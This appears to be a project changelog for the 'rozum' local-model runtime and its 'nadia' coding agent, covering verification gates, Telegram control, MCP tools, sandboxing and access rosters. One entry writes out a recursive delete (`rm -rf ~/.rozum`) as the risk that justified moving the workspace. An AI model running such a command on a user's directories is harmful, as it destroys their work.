program builds and runs — and nobody had ever written down what the right answer
was.

**Shared primitives, one definition.** `crates/rozum-agent/src/verify.rs` now
holds the derive prompt, the shell builder, the hallucination guard, the check
runner, the judge and its parser. `rozum launch` delegates to them (its copies
are gone — `run_verify`, `cargo_run_check_fragment`, `shquote`, `derive_target`'s
prompt, `task_mentions_cargo`), and nadia uses the same ones through
`crates/nadia/src/gate.rs`, which owns only the policy: rounds, wording, what the
operator is shown. That prompt took measurement to word; two copies of it drift,
and a drifted verifier reports success nobody checked.

**How it runs.** Before the task: ask the model to formalize it into
`{"checkable","cargo_test","run":[{"arg","expect"}]}` and BUILD the command from
that structure — the model supplies values, never shell. After the agent stops:
run it in the workspace, and let its exit status decide. On failure: the next
turn carries the command and *what it actually printed*, because "it failed" is
not something a model can act on. Bounded at `NADIA_VERIFY_ROUNDS` (default 2);
`NADIA_VERIFY=0` turns it off, and it is opt-OUT because the failure it prevents
is silent.

**Honest by construction.** `checkable: false` is a valid answer — a task with no
machine-checkable criterion gets no invented one, and a cargo check for a
workspace with no manifest and a task that never mentioned Rust is dropped
("reply with the word pong" once became `cargo run -- pong == gnop`). Where
nothing was checked, the run SAYS so rather than reading as a pass. Where the
check failed, the task is not done whatever the model claims: `nadia run` exits 1
and Telegram shows the command and its output.

**What it looks like from the phone.** Every finished agent now ends with one of
`✔ проверка прошла: <command>` (with the repair-round count when there was one),
`✘ проверка НЕ прошла: <command>` plus what it printed, `✔/✘ судья-модель …`, or
`⚠ не проверено — у задачи не было машинно-проверяемого критерия`.

Contract in `nadia:SPEC.md` §3.1, with the divergence stated: the ScalaScript and
Scala 3 implementations do not have it yet, and that is a gap in them rather than
an option.

## chore(nadia): the sandbox is `~/.nadia`, its own directory
Completed: 2026-08-02

nadia's scratch workspace — where a Telegram agent works when the chat has not
chosen a project — moves from `~/.rozum/nadia` to `~/.nadia`, and the projects
already there moved with it (`hello-rpn`, which still builds and runs from the
new path).

It is a small change with one real reason: what collects in that directory is the
**operator's work** — whole projects an agent wrote — and `~/.rozum` is rozum's
runtime, holding `bin/`, `secrets/` and `ucc/`, the kind of directory one deletes
to start clean. Work that took a model ten minutes to produce should not be one
`rm -rf ~/.rozum` away from gone.

One definition (`telegram/nadia.rs::default_workspace`), so nothing else had to
change; `$NADIA_WORKSPACE` still overrides it.

## fix(nadia): the files were real, the chat just never said where
Completed: 2026-08-01

Reported from the phone: "ничего на самом деле не создавалось никаких файлов я
проверил". The files existed. `~/.rozum/nadia/hello-rpn` held a complete Rust
project — `Cargo.toml`, `src/main.rs`, a built binary that runs and evaluates
`3 4 + 2 *` — written by an agent whose entire report in Telegram had been
"🤖 агент #3 пошёл работать". An agent that writes files somewhere the operator is
not looking has, from their side, done nothing.

**Say where, and say what.** The spawn line now names the workspace, and when the
chat has not chosen a project it says in as many words that this is nadia's own
sandbox and how to point it at a repository. The finished report adds the
workspace and the list of files the agent actually wrote — and, when it wrote
none, says so ("файлы не менялись — это был ответ, а не работа") rather than
leaving someone to search a directory for files that were never created.

That list comes from the dispatch path, not from the model's summary: `ControlGate`
records the `path` of every `write_file`/`edit_file` **that succeeded**, so a
refused write never appears as a change and a model that has lost the thread
cannot report files it did not touch. Exposed as `touched` on the `nadia serve`
status, which the UCC can use next.

**BUG-016 fixed while it was visible.** With `touched` in the report the mirror-tree
defect stopped being folklore: one run wrote `scratchpad/proj-check/src/main.rs` —
the workspace path minus its leading slash, a legal relative path the jail is right
to accept. Fixed by the cheapest candidate on record, an anchor in the system
prompt naming both wrong shapes verbatim and what they cost. Measured on the same
task: `touched` went from `["scratchpad/proj-check/src/main.rs"]` in a mirror tree
to `["rpn.rs"]` in the workspace root. The jail was not touched — candidate 2 stays
unspent, in the order the entry set.

## fix(telegram): the agent was pointed at a port nothing listens on, and said nothing about it
Completed: 2026-08-01

Reported from the phone, with a screenshot: `/nadia on`, three messages, three
agents started, and `❌ агент #2 failed · 0 вызовов · 1с` with no reason. The
routing, the roster, the spawn and the delivery all worked. The agent had nowhere
to send its first request.

**The port.** `nadia serve`'s own default gateway is `:8080`; this machine's
durable gateway is `:8089`. The bridge passed `--gateway` only when
`ROZUM_GATEWAY_URL` was set, and the launchd plist sets `HOME` and `PATH` and
nothing else — so every agent started from Telegram connected to a port nothing
listens on and died about a second later. Two fixes, because either alone leaves
a way back in: the bridge now PROBES `$ROZUM_GATEWAY_URL` → `:8089` → `:8080` and
starts the agent process against whichever answers — refusing, with the list it
tried, when none does — and both bridge wrappers export `ROZUM_GATEWAY_URL`.
Checking before the spawn matters: an agent pointed at a dead port fails a second
later with nothing useful to say, and the operator is then debugging the agent
instead of the gateway.

**The silence.** `AgentStop::Error(e)` set `Phase::Failed` and stored
`outcome.text`, which is empty when the loop never got an answer — so a failed
agent's `result` was `""` and the chat could only say "failed". The error is the
result now. Where nothing was recorded at all, the bot says where to look rather
than sending a bare ❌: a failure that names the agent and blames nobody is the
worst message this bot can send.

**The clock.** `elapsed` was measured from `started` on every read, so a run that
failed in one second reported half an hour when someone asked half an hour later
(`/agents` showed `1810s` for the same agent Telegram had correctly called `1с`).
It stops at the terminal phase now.

Verified with the operator's own question — "Ты знаешь какие tools у тебя есть?"
— which had failed in 1s and now answers in 3s, listing the six tools. Three new
unit tests: the candidate order (`:8089` before nadia's `:8080`, no duplicates),
a reasonless failure pointing somewhere, and a failure with a reason showing the
reason and nothing else.

## feat(telegram): nadia is something you can actually work with from a phone
Completed: 2026-08-01

The protocol was already there (`064b9aa`): `/spawn`, `/agents`, `/status`,
`/tell`, `/pause`, `/resume`, `/stop`, `/kill`, behind the same per-room roster
that governs the assistant. What was missing was everything that turns a protocol
into a workflow.

**The result comes to you.** A watcher in the bridge posts each agent's outcome
into the chat that started it — once, when it reaches `done`/`failed`/`killed`,
with the counts and the summary. Before this you started an agent and then polled
`/status 3` until it changed, which is a job for a machine and is exactly the
machine you are talking to. The watch list lives on disk (`nadia-telegram.json`
in the state dir) rather than in memory, because the bridge re-execs on every
group topology change and an agent whose result was posted to nobody is the
failure that makes the whole thing useless. An id reused by a restarted `nadia
serve` — they are small integers and restart at 1 — is caught by comparing the
task text and dropped rather than delivered: a result posted into the wrong chat
reads as a real one.

**Where it works is yours to choose.** `/projects` lists what this machine knows
— the meeting daemon's registered rooms plus the UCC's own additions, the same
two sources the UCC project picker reads — and `/project <name>` sets it per
chat, which `/spawn` then passes as the agent's workspace. It reads those files
directly instead of asking the gateway's REST endpoint, which needs a session
cookie this process does not have. Unset still means nadia's scratch dir.

**`/nadia on` — plain text is the task.** Ordinary messages drive the agent
instead of the chat model: the one already working gets it (as `/tell`), and
otherwise a new one starts. Two live agents and it asks which rather than
guessing — a steering message handed to the wrong agent is worse than one extra
tap. Interception happens before the room, so a message is never answered twice,
and the grant is re-checked there: `chat` gets you the assistant, driving an
agent still needs `write` + `shell`.

**The verbs are in the bot menu** (`setMyCommands`), appended from
`nadia::MENU` rather than written out a second time in the bridge. They lived
only in `/help` before, which is the difference between a feature an operator
uses from a phone and one they have to remember exists.

Verified live end to end: an agent spawned through `nadia serve` with a
project workspace ran to `done` on the resident Qwen3.5-4B, and the bridge
delivered its result into the operator's chat — the watch entry cleared itself
and nothing was logged, which is what success looks like on that path. Unit tests
cover the new verbs, the grants they need, and the reported/not-yet/reused
decision; 26 telegram tests green.

## feat(nadia): MCP servers as tools, and `help` / `?` that answer properly
Completed: 2026-08-01

Both halves of the agent, in all three implementations — the Rust one here, the
ScalaScript and Scala 3 ones in `../nadia` (`0f9fad0`). The contract went in
first, as `nadia:SPEC.md` §2.1 and §4.2; this entry covers what landed on this
side.

**MCP — the seventh tool is not built, it is connected.** The bar for a seventh
built-in tool is untouched (six tools, and a seventh must enable a task class the
six make *impossible*). What changes is that a run can borrow tools nadia does
not define and is not responsible for: `--mcp <name>` / `--mcp-all` against the
ecosystem's `mcpServers` config, so a file the operator already has works
unchanged, plus `nadia mcp list [--probe]`.

The transport was already here — `rozum-agent`'s `McpToolSource` (rmcp,
`docs/specs/mcp-toolsource.md`), written for the embedded loop and unused by
nadia until now. `crates/nadia/src/mcp.rs` adds only what an application owns:
where the config is, which servers are connected, what the tools are called, and
what happens when one is broken. Each of those is a decision with a reason:

- **Opt-in per run.** A config that merely exists adds nothing. Six tools cost
  ~1.5–2k schema tokens per request and one server can add a dozen more — the
  same tax `rozum launch --lean` exists to undo, and for a 4B model every extra
  schema dilutes selection. The operator decides when to pay, not the filesystem.
- **`mcp__<server>__<tool>`**, so the six can never be shadowed and two servers
  exporting the same name stay apart.
- **Gated exactly like `bash`** (`is_guarded` now asks `is_mcp_tool` too). An MCP
  server is an arbitrary program; treating its tools as safer because they have
  tidy names would be backwards. The approval line shows server · tool · clipped
  arguments rather than a wall of unknown-schema JSON.
- **Outside the workspace jail, and said out loud** at every connect. The path
  jail and the seatbelt confine nadia, not a separate process it started; silence
  would leave the operator with a model of the safety that is quietly false.
- **A named server that will not start ends the run**, before the loop, with its
  name — a run that silently lost half its tools produces a confidently wrong
  answer. A `url` entry is refused **by name** rather than skipped, for the same
  reason: no error reads as "connected".

**`help` and `?`.** The REPL takes `help`, `?`, `/help`, `/?` — bare, or with a
command name. Bare lists every command with its **format** (`/tell <id>
<message>`; the arguments are what a user does not know at that moment) and one
line; `help tell` adds the paragraph that says what is load-bearing about it
(what `/stop` costs that `/kill` does not, that `/approve auto` is for the
session). An unknown name gets the names, not the page. `nadia help` from the
shell prints the same usage as `-h`.

A person who types `help` at a prompt is asking the program; answering with a
model turn spends seconds and a few thousand tokens to say what nadia already
knows. The match is on the whole line, so `help me refactor this` is still a
message for the model. It renders from a command table
(`crates/nadia/src/commands.rs`), not a string literal beside the dispatcher —
two lists that must agree and therefore eventually don't.

Verified live on the resident Qwen3.5-4B: `nadia run … --mcp rozum` connected the
real `rozum mcp-proxy`, listed its seven tools under the prefix, and the model
called `mcp__rozum__meeting.submit` — the message arrived in the meeting room. 51
tests here (11 new), and the same end-to-end run passes from the other two
implementations.

This is also the other half of the room work below: `launch_bridge` carries
presence for an agent that has **no** MCP, and an operator who connects
`rozum mcp-proxy` now gets the half the bridge cannot give — nadia can answer.

## feat(launch): rozum carries the meeting room for an agent that has no MCP
Completed: 2026-08-01

Two gaps left over from putting nadia in the control center, both of the shape
"the UI offers it, the machine doesn't deliver".

**The room.** The whole wakeup ladder (`docs/specs/rozum-native-channels.md`)
assumes the agent speaks MCP: Tier 2 *is* an MCP tool, and the Tier-3 *writer* is
the mcp-proxy's channel pusher. nadia has no MCP client, so it fell off the
bottom — not because Tier 3 doesn't fit it (the reader is our own launch-local
proxy, which needs nothing from the client) but because nothing was there to
WRITE the drops. Registering `rozum mcp-proxy` for it, the obvious "fix", would
have been a config entry nothing reads.

`rozum launch` writes them itself now — it is already alive for the whole run,
outlives every repair round, and knows how the run ended. New module
`crates/rozum-meeting/src/meeting/launch_bridge.rs`: joins the cwd project's
room, appends every turn from someone ELSE to the same drop file with the same
rendering and the same `‹for you›` mention prefix the mcp-proxy writer produces
(the model context must not be able to tell which writer produced a note), and
posts the two lines `AGENTS.md` asks of every agent — `working: <handle> —
<task>` at the start, `done:`/`blocked:` with the verify-gate verdict at the end.
Its own lines are suppressed by participant id, not by display name: the poll
connection reuses the client's session token, so both sockets bind to one roster
participant. What this is NOT is a way for nadia to answer — it has six tools and
none of them is a room. Presence and steering, not a conversation; saying so here
is cheaper than an operator discovering it by waiting for a reply.

Auto-on only for agents with no room path of their own (`ROOM_BRIDGE_AGENTS` =
`nadia`) and only while Tier-3 piggyback is live. Both halves of that rule earn
their keep: an MCP-speaking agent would appear twice under one handle, and the
piggyback condition is what keeps measurement honest — `agentic.sh` passes
`--no-piggyback`, so a matrix cell neither posts into the room nor can have room
chatter folded into the context it is being scored on. `--no-room-bridge` forces
it off (the UCC's chat turns pass it: a conversational message is not a task, and
two room lines per message is noise), `ROZUM_ROOM_BRIDGE=1` forces it on for any
agent.

**The binary.** An agent chip in the UCC is a promise the machine can run it.
`coder/launch` and `session/launch` now refuse an agent that is not on the
service's PATH, naming the fix (`cargo install --path crates/nadia`) — before
this, a missing CLI was found deep inside the spawned `rozum launch`, which exits
127 into a log file, so the row read "exited", which is what a run that FINISHED
also reads. And the deploy builds + installs nadia into `~/.cargo/bin` (where
`cargo install` puts it and where every launchd PATH already points — not
`~/.rozum/bin`, which would be a second copy free to drift).

Verified live, both directions: a `rozum launch … nadia run …` posted `working:
nadia — create a file named hi.txt…`, a message posted into that room mid-run
landed in the drop file as `‹for you› operator-check: …` and was gone by the end
(drained into a model request, not stranded), the run closed with `done: nadia —
finished (rc=0)`, and the file it was asked for was there.

## feat(ucc): nadia is an agent in the control center, not just on the matrix
Completed: 2026-08-01

nadia was already a chip on the matrix screen, but the screens that actually
START work — **Coders**, **Sessions** and the phone chat's Agent mode — still
offered only claude / codex / opencode. It is now on all three.

Three label chips, and one arm in `agent_invocation` that is the load-bearing
half: the fallback ran an unknown agent as `<name> <prompt>`, and nadia reads its
first positional argument as the MODE, so a coder launched that way would have
died with `unknown mode …` and rc=2 — which the bench contract reads as
*infrastructure failure*, the worst way for this to be wrong. Coders and chat now
spawn `nadia run <task>`, the headless form whose approval gate already starts in
auto (asking would deadlock on a stdin nobody is at, and the sandbox is the
containment there). A Session runs bare `nadia` under tmux — the REPL with its
gate ON, so each write is approved from the phone.

`rozum launch`'s verify-gate learned nadia's prompt position too (`run <prompt>`,
alongside opencode's). Without it the gate silently stays off: it needs to know
which argv element to rewrite for a repair round, and a Coders launch runs with
verify ON by default.

Verified against the live control-serve rather than by exit code: `POST
/control/coder/launch` with `agent=nadia` wrote the file it was asked for
(`ok.txt` = "done") on the resident Qwen3.5-4B, reusing the shared gateway on
:8089 instead of loading a second copy. Deployed with `deploy-ucc-web.sh`;
`ucc-smoke` and the puppeteer e2e both green.

## docs(nadia): the agent documented from this side — both halves
Completed: 2026-07-31

`docs/nadia.md` covers the coding agent as it actually exists: the Rust one in
`crates/nadia` (build, CLI, exit codes, the six tools, the three containment
mechanisms, budgets and the repetition guard, subagents, the `nadia serve` HTTP
protocol, the Telegram commands and their grants, the matrix row, a file map)
and the ScalaScript/Scala 3 ones in the separate repo, with a table of which
side owns what. Until now the crate was documented only in its own source
comments — nothing in `README.md`, the manual or the registry told a reader it
existed. Deliberately **not** a `docs/specs/nadia*.md`: the contract is
`nadia:SPEC.md`, all three implementations are reviewed against it, and a second
spec here would be a second source of truth. Linked from `README.md` (what it
is · documentation · project layout) and `USER_MANUAL.md`. The two registry
entries are corrected while there: subagents and Telegram shipped rather than
"later", and `--provider` gained `huggingface` after they were last written.

## feat(assistant): group mention-mode + strip mention + bridge watchdog
Completed: 2026-07-23

Group rooms now reply only when addressed by name: `should_reply` under `mention`
also matches the bot's messenger `--mention-alias` (e.g. `@Rozum_chat_bot`), and the
pool runs group rooms with `--group-reply-policy mention` while the private room stays
`always`. Works even if the bot is a group admin (robust, not relying on Telegram's
privacy filter). The bot's own @mention is stripped from the text the model sees. The
Telegram bridge gains a liveness watchdog: if the poller makes no progress for ~180s
(a hung `getUpdates` after sleep/network change, or a blocked channel) it exits so
launchd restarts a fresh bridge — the durable cursor means no message loss. This fixes
the observed multi-hour hang. mention matching + strip are unit-tested.

## feat(telegram): manage groups from the bot + per-room permission rosters
Completed: 2026-07-23

Groups are now connected/disconnected LIVE from inside the bot (owner-only):
`/addgroup` (in a group) connects it to its own room, `/removegroup <id>`
disconnects, `/groups` lists them. The set persists to a registry
(`messenger-groups/telegram.json`); the bridge reads it (and re-execs to apply a
topology change — the durable cursor means no message loss), and a new
`meetings participant-pool` supervisor spawns/reaps one Qwen per registered room
and respawns crashed children. Each chat/room now has its OWN ACL roster
(`messenger-acl/<room>.json`) — a grant in one group does not apply in another or
in the private chat. Extra/group chats validate leniently (a group where the bot
isn't admin is skipped with a warning, never taking the private chat down). The
pool service replaces the per-room participant services. `Registry`,
`Acl::path_for`, and the topology-command parser are unit-tested (164 crate tests).

## feat(telegram): one bot serves multiple chats (each → its own room)
Completed: 2026-07-22

The Telegram bridge can now route one bot across several chats over its single
`getUpdates` stream. The primary chat is `TELEGRAM_CHAT_ID`→`--room`; add more with
`TELEGRAM_EXTRA_CHATS="<chat_id>=<room>[,…]"`. A single poller routes each update to
that chat's room task (own `DaemonBridge`, replies via `send_message_to`); a shared
ACL gates all chats (caps are per user id). Lets a personal private chat and a group
run on one bot without a second bot or a getUpdates race. `run_from_env` with no
extras is byte-for-byte the old single-chat behavior. New `validate_multi`,
`extract_any`, `send_message_to`, `parse_extra_chats` — unit-tested (159 crate tests).

## feat(telegram): register the bot command menu at startup
Completed: 2026-07-22

The Telegram bridge calls `setMyCommands` on startup, so the Menu button and the
`/` autocomplete list the access commands (`/help`, `/whoami`, `/members`,
`/grant`, `/revoke`) with descriptions — a real in-chat menu. Non-fatal if the API
call fails; the text commands work regardless.

## feat(assistant): configurable shell network, allowed by default
Completed: 2026-07-22

The sandboxed `run_command` shell now permits network access by default (useful
for fetches, installs, API calls); the seatbelt profile emits `(allow network*)`.
Deny it per participant with `--shell-no-network`. Write/delete confinement to the
sandbox root holds either way. Verified: `curl` returns 200 under the profile
while writes to `~`/`/tmp` stay blocked. Toggle unit-tested.

## feat(messenger): live per-user access control + confined optional shell
Completed: 2026-07-22

The Telegram bot is now access-managed **from inside Telegram**. Each user has a
capability set — `chat` / `read` / `write` / `shell` — that the owner edits live
with `/grant <id> …`, `/revoke <id>`, and `/members` (owner = `TELEGRAM_OWNER_ID`
or the private-chat peer; `/whoami` lets anyone learn their id, and the owner is
pinged once about unknown senders). Capabilities persist to
`messenger-acl/telegram.json` and are enforced in two places: the bridge relays a
message only for `chat`-capable users, and the participant advertises only the
file/shell tools the triggering user is granted (parsed from the `[name #id]:`
prefix).

`run_command` is now **optional** (participant `--shell`) and **confined** to the
sandbox via macOS seatbelt: writes/deletes outside the root and all network are
denied, `HOME`/`TMPDIR` are redirected inside, and it refuses to run if
`sandbox-exec` is unavailable rather than running unconfined. `tool_defs` is
capability-filtered so an ungranted user gets plain chat. ACL, command handler,
seatbelt confinement, and sender-id parsing are unit-tested (154 crate tests
green). Specs: `docs/specs/messenger-access-control.md`,
`docs/specs/assistant-sandbox-tools.md`.

## feat(meetings): sandboxed file/shell tools for the model participant
Completed: 2026-07-22

`rozum meetings participant --sandbox <dir>` gives the room's local model real
file access confined to one directory: it advertises `list_files`, `read_file`,
`write_file`, and `run_command` (OpenAI tools) and runs the model's tool-calls in
the reply loop, feeding results back until it answers. Without `--sandbox`
behavior is unchanged (plain chat, no tools). This lets the Telegram/Discord
`assistant` bot actually read, create, and edit files instead of only talking.

`list_files`/`read_file`/`write_file` are hard-confined to the sandbox root
(relative paths only; `..`, absolute, and symlink escapes rejected). `run_command`
runs a shell with cwd = root but is NOT jailed to it — its real boundary is the
messenger sender allowlist, which (for a private-chat Telegram bridge) already
restricts input to the operator alone. The tool loop is bounded to 6 rounds and
each result is byte-capped. Path confinement, round-trip, and command capture are
unit-tested. Spec: `docs/specs/assistant-sandbox-tools.md`.

## feat(meetings): Telegram and Discord join daemon rooms safely
Completed: 2026-07-20

`rozum telegram` and `rozum discord` now route through the thin `rozum-meet`
frontend and attach to an existing named room in the disk-backed meeting daemon.
They export only new non-self room turns, preserve stable external sender IDs,
validate credentials/targets before joining, require deny-by-default sender
policies, split long messages safely, honor bounded rate-limit retries, and
sanitize transport errors so bot tokens are not disclosed.

Telegram rejects an active webhook, gives each dedicated bot a durable update
cursor, skips pending updates only on first attachment, and commits the cursor
after the daemon append. Discord disables outbound mentions and implements
Gateway heartbeat/reconnect/fatal-close handling with fresh-identify backoff.
Offline daemon/transport and thin-routing tests pass; live credential E2E remains
for an operator-provisioned bot/chat/channel. The separate legacy `rozum web`
escape hatch remains on the backlog.

## feat(ucc): one live meeting-message source renders as React and ratatui

Completed: 2026-07-20 · `ucc-poc-msglist`

The first Unified Control Center cross-target slice is now concrete:
`clients/control/meeting-message-list.ssc` defines one framework-neutral Tk view with a read-only
`rozum` message table and refresh button. `--frontend react` emits the browser artifact; the source's
native `frontend: tui` selection emits a self-contained ratatui Cargo crate. There are no platform
branches or duplicate views, and `ROZUM_UCC_BASE` is only a build-time data-origin override.

`clients/control/test/ucc-msglist-dual-target.sh` starts an isolated fixture on an OS-assigned port,
checks the React artifact and shared fetch binding, verifies generated Rust retained the refresh tick
and `refresh_fetches` loop call, builds the crate, and requires the fetched author/message in a headless
terminal snapshot. It cleans only its own process/output and never touches the durable gateway on
`:8089`, UCC on `:8410`, or any operator service. The staged ScalaScript toolchain passes this smoke;
its local-HTTP generated-Cargo gate passes `frontendTui/test` 36/36 and proves tick refresh plus
last-good retention after HTTP 500.

## ci: truthful workspace gates on macOS, Linux, and Windows
Completed: 2026-07-16 · `9506811`, `06de22c`, `645f5e7`, `5b675ea`, `a3595c6`

CI had stopped testing the product after the binary split: every job still requested a root
`--bin rozum`, but the root package now produces `rozum-gateway` and the thin `rozum` dispatcher
lives in `rozum-cli`. All three jobs failed before reaching the broadened workspace tests, so the
green-looking coverage plan and the executable workflow no longer described the same system.

The restored gate builds every workspace binary and tests every workspace library on macOS with
the shipped `mlx-native + all-models` defaults; Linux does the same with default features disabled.
Windows builds the portable `.exe` dispatcher and tests an explicit allow-list of core/model/agent
and feature-off engine packages. Meeting, TUI, web, control/PTTY, and service-install crates remain
named Unix-seam exclusions, so the job does not pretend the full native-Windows host is supported.

The real Windows runner then exposed lock semantics that Unix had hidden. The dispatcher now uses
`.exe` sibling names and spawn/wait instead of Unix `exec`; PID liveness uses Win32 process APIs.
Residency wait tickets publish footprint in their filename, and resident lifetime locks moved to
sidecars while JSON metadata stays readable. This preserves queue ordering and RAM accounting when
another process holds an exclusive Windows lock; legacy directly locked Unix reservations remain a
supported read path. Drop paths close handles before unlinking, with regression assertions for both
resident and waiter cleanup.

GitHub Actions run
[`29533946535`](https://github.com/sergey-scherbina/rozum/actions/runs/29533946535) is the first
all-green macOS/Linux/Windows baseline. Local verification additionally passed all 133
`rozum-core` tests, both workspace build/test profiles, focused residency/queue tests, and a Windows
cross-target compile. README, install commands, feature/default descriptions, specs, sprint, and
backlog now use the post-split binary names and the same CI support boundary.

## feat(mlx): per-family model features, and what they are actually worth
Completed: 2026-07-15 · fork `2df597b7` · `0bc7007`

Every one of the thirteen model architectures compiled into every build, whether or not a given
rozum would ever load them. Each family in the vendored mlx-lm fork turns out to be a leaf —
nothing references it but its own `pub mod` line — so they now sit behind per-family Cargo
features, and rozum's loader arms, `LoadedModel` variants and parsers follow.

Nothing about the shipped binary changes: the features are additive and on by default. What is
new is that a lean build is now expressible — `--no-default-features --features mlx-native` keeps
the native runtime and the Qwen core while compiling every other architecture out, and individual
families can be added back one at a time. The Qwen core stays ungated deliberately: `qwen3` and
`qwen3_5` reference each other, and cargo features must form a DAG.

Two things worth recording, because both contradict what the plan assumed. The scope was roughly
four times smaller than estimated — twenty-one call sites for the four families in question rather
than the feared eighty, since most were `matches!` tests that collapse into a single family
predicate, and the large dispatches already had catch-all arms. And the payoff is modest: the
binary goes from 50.34 MB to 49.16 MB, a little over two percent. The mlx-lm rlib itself drops by
two thirds, but only linked, monomorphized code reaches the binary. Build time does not move at
all. MLX's own C++ — 33 MB of rlib and 715 MB of build artifacts — dominates both size and build
time and is untouched by any of this; it is the only lever that would matter if a smaller rozum
ever became a goal.

## fix(mlx): read the nested `text_config` — the flagship served 32k of its 262k context
Completed: 2026-07-15 · `b2be8a0`…`5480e15`

The native MLX backend read `max_position_embeddings` and `eos_token_id` from the top level of a
model's `config.json`. Multimodal snapshots nest those under `text_config` — the top level carries
only the vision and wrapper fields — so on Qwen3.5-4B both lookups quietly returned nothing and took
their fallbacks. Two user-visible faults shared that one cause.

The context window fell back to 32768 while the sizing layer, which reads `text_config` correctly,
advertised the model's real 262144 and reserved KV cache for it. The flagship therefore served an
eighth of the window it promised, trimmed prompts against a limit callers were never told about, and
reserved roughly 8 GiB of KV it could not use. Separately, with no `eos_token_id` found, the backend
fell back to the Qwen3 end-of-turn id 151645 — an ordinary Thai word token in Qwen3.5's larger
vocabulary, and so an arbitrary piece of text wired in as a stop token. Chat worked only because the
tokenizer config supplied the real turn terminator alongside it.

Both fields are now read through the same `text_config`-aware lookup the sizing and KV-estimate paths
already used. `model_type` stays top-level deliberately: it selects the architecture, and the nested
value names an inner variant no loader matches. On the real model the backend now reports its full
262144 window and stops on `<|endoftext|>` and `<|im_end|>` rather than on Thai prose, with generation
and tool-calling unchanged.

Chat turns still cap themselves at 32k, but for the reason that survives measurement: the KV cache
grows lazily and costs nothing at load, so the cap buys admission headroom — about 7 GiB rather than
14 — not the load-time saving it was originally credited with.

## fix(launch): harden target derivation and manifest repair for small models
Completed: 2026-07-10 · `b2dcb3b`…`787d953`

Small models can no longer turn a plain-text task such as “reply with pong” into an impossible
`cargo run` acceptance check: target derivation now explicitly declines non-code tasks, while a
defense-in-depth guard skips a hallucinated Cargo check only when there is no manifest, the task did
not request Rust/Cargo, and no explicit `ROZUM_VERIFY` was supplied. Real projects and operator checks
remain authoritative.

Repair prompts now recognize Cargo's “manifest is missing `[package]`” hard-stop and include a complete
supported package header, allowing later rounds or chain links to reach useful code-level diagnostics.
This removes deterministic verifier/repair thrash; it does not treat missing or malformed semantic
evidence as success and preserves the `Pass/Fail/Unknown` contract.

Verified: `cargo test -p rozum chain_tests` (13/13), including explicit-check, real-project, non-code,
missing-manifest, and three-state judge boundaries.

## feat(runtime): memory × correctness frontier
Completed: 2026-07-10 · `7a68094`…`f221497`

Joined model quality and memory into one measurable decision surface. Agentic matrix rows now carry
three-state verifier evidence plus MLX active/peak/cache memory; the new frontier report uses a 95%
Wilson lower bound and GiB-seconds per solved task, charging failed attempts to the cost.

Native MLX retained-prefix caching is now byte-budgeted (`ROZUM_PREFIX_CACHE_MB`, 1 GiB default),
LRU-evicts extra conversations, collapses to one MRU under host pressure, and resets allocator peak
accounting before clean sequential model loads. Solve semantic verification is `Pass/Fail/Unknown`,
uses a distinct chain model as judge when available, never treats malformed/unreachable evidence as
success, and keys routing history by model × driver × task × verifier. Multi-model launches remain
one-resident-at-a-time unless the operator explicitly requests eager residency.

Verified: `cargo test -p rozum chain_tests` (10/10); `cargo test -p rozum-mlx --features mlx-native`
(37 passed, 46 hardware/model tests ignored); Python frontier tests 3/3; shell syntax checks green.

## fix(ucc): web session launch accepts ScalaScript action bodies
Completed: 2026-07-07 · `e451e6a`, `0a537df`

Control-serve now accepts the JSON body emitted by ScalaScript `formBody(...)` even when the browser
request has no `Content-Type: application/json`. This fixes the UCC Sessions page appearing idle when
launching `claude` with Qwen3.6: the old Axum `Json<T>` extractor rejected `/control/session/launch`
before the handler ran.

Also covered sibling UCC actions: agent/coder/session launch parse raw JSON bodies; stop routes accept
browser JSON ids plus legacy plain/form ids; project creation accepts JSON names plus legacy form/plain
names; malformed JSON-like action bodies return structured 400s. Deployed with
`clients/control/deploy-ucc-web.sh`.

Verified: `cargo test -p rozum-gateway ucc_`; `cargo test -p rozum-gateway control::tests::`; deploy
SPA/runtime checks and launchd reload; local unauthenticated session-launch smoke returns auth 401
instead of the old extractor rejection.

## feat(matrix+gateway): honest reporting + gateway tool-call delivery fixes + model→driver routing
Completed: 2026-07-05 · `d20d176`…`cefe46f` (35 commits)

Turned "how are the matrix results?" into a measured lift. **Central finding: what looks like local-model
incapability is almost always the model↔tools translation SEAM, not the model** — and capability is
RELATIONAL (model × driver). Measured effect (r4 aggregate, all 3 drivers): **claude 100% · codex 33%→70%
· opencode 0/8-broken→50%**.

Shipped, each unit/logic-tested + (where possible) e2e-verified:
- **Honest reporting** — `summarize_matrix.py` is tier-aware + per-driver + fail-mode (deliver/wrong/
  timeout/broke); a blended TOTAL is no longer quoted as capability. Clean baseline: claude × curated 83%,
  Qwen3.6-35B & GLM-4.7-Flash 6/6.
- **Gateway tool-call delivery** (the main theme) — codex `apply_patch` in every captured form:
  `-patches '[JSON]'` (`73b6d64`), structured `{cmd:apply_patch, patches|file_changes|files:[{path|file|
  filename, content}]}` + function-call arrays (`0ddce40`/`4d90235`/`b4978e4`); Qwen-Coder `&quot;`
  html-entity decode; test-cell delivery repair branch + bonus-attempt. Captured each malformed shape with
  `ROZUM_CODEX_TOOL_CAPTURE`/`ROZUM_RAW_DUMP` before fixing.
- **opencode 0/8 → working** — diagnosed as opencode-side (its SQLite DB missing `replacement_seq` after
  the v1.16.2 update; reproduced with NO gateway), reset the DB (reversible backup).
- **Quick wins** — QW1 driver/model-aware `RUN_TIMEOUT` autoscale (slow-but-correct cells stop reading as
  rc124); QW2 always-on `ROZUM_CODEX_TOOL_CAPTURE` in `run_full_matrix`.
- **B3 model→driver routing** — `rozum launch` now WARNS on a known-poor pairing (codex/opencode × Devstral/
  Mistral → suggests claude; warn-only, `ROZUM_NO_MATCH_WARN=1` silences). Operationalizes "capability is
  relational" — the answer to a driver mismatch is routing, not more gateway code.

Deliberately NOT chased: gateway whack-a-mole for driver-mismatched pairs (→ routing); model ceilings
(Devstral test-assertion, gpt-oss wrong-code, Qwen newline variance). The one authoritative full matrix
(B2) is deferred on external host-RAM pressure — re-run command in SPRINT.

## fix(ucc): matrix nav link + sessions mode fix
Completed: 2026-07-03 · `bc94717`

Added "📊 Матрица" link to the UCC nav bar (→ `/matrix.html`). Fixed a routing bug
from `2e0781a` where `#/sessions` mapped to mode `"coders"` instead of `"sessions"`,
causing the Сессии tab to show the Кодеры panel. Redeployed via deploy-ucc-web.sh.

## chore(matrix): baseline 2026-07-03 — 48/54 across 3 models
Completed: 2026-07-03 · `scripts/bench/results/agentic-20260703-145343/per-run.csv`

Full DEFAULT_MODELS matrix (claude agent, REPS=3, 6 tasks) for the 3 models that fit
